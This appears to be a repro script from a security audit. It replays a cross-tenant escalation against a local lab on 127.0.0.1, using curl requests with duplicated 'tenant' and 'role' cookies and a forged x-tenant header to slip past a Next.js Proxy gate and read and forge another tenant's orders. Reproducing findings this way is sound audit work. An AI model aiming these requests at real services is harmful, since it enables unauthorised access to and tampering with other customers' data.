#!/usr/bin/env bash
# Replays the Proxy-identity escalation against a lab built by audit/lab.sh.
# Usage: ./audit/repro/tenant-escalation.sh [port]
set -uo pipefail
PORT=${1:-3210}
BODY='grep -o <main>.*</main> | sed s/<!-- -->//g'
probe() {
  local cookie=$1 header=${2:-}
  local body
  if [ -n "$header" ]; then
    body=$(curl -s -H "Cookie: $cookie" -H "x-tenant: $header" "http://127.0.0.1:$PORT/tenant")
  else
    body=$(curl -s -H "Cookie: $cookie" "http://127.0.0.1:$PORT/tenant")
  fi
  printf 'Cookie: %-26s x-tenant: %-7s -> %s\n' "$cookie" "${header:-<none>}" \
    "$(echo "$body" | grep -o '<main>.*</main>' | sed 's/<!-- -->//g')"
}
curl -s -X POST "http://127.0.0.1:$((PORT + 50))/reset" >/dev/null
probe "tenant=acme" "victim"
probe "tenant=evil; tenant=acme" "victim"
probe "tenant=acme; tenant=evil" "victim"
probe "tenant=evil; tenant=acme" ""
echo "# a page that reads its own cookie, no Proxy code involved"
for cookie in "role=admin" "role=evil; role=admin" "role=admin; role=evil"; do
  page=
  page=$(curl -s -H "Cookie: $cookie" "http://127.0.0.1:$PORT/gated" | sed 's/<\/main>.*//')
  printf 'Cookie: %-26s gate: %-7s -> %s\n' "$cookie" \
    "$(echo "$page" | grep -o 'gate\.\[[^]]*\]' | head -1 | sed 's/<!-- -->//g; s/gate\.\[//; s/\]//')" \
    "$(echo "$page" | grep -o 'role\.\[[^]]*\]' | head -1 | sed 's/<!-- -->//g')"
done
echo "# the tenant data is another process: pid is the ops service, appPid is Next"
curl -s -H "Cookie: tenant=acme" -H "x-tenant: acme" "http://127.0.0.1:$PORT/api/orders"
echo
echo "# gate skipped, so the client's own x-tenant reaches the other process"
curl -s -X POST -H "Cookie: tenant=evil; tenant=acme" -H "x-tenant: victim" \
  --data "forged-for-victim" "http://127.0.0.1:$PORT/api/orders"
echo
echo "# gate ran, and the Proxy injected the last copy of the cookie"
curl -s -H "Cookie: tenant=acme; tenant=evil" "http://127.0.0.1:$PORT/api/orders"
echo
echo "# the victim's own read returns the row it never wrote"
curl -s -H "Cookie: tenant=acme; tenant=victim" "http://127.0.0.1:$PORT/api/orders"
echo
echo "# the data service alone: no cookie, no session, only the header it is handed"
curl -s -H "x-tenant: victim" "http://127.0.0.1:$((PORT + 50))/orders"
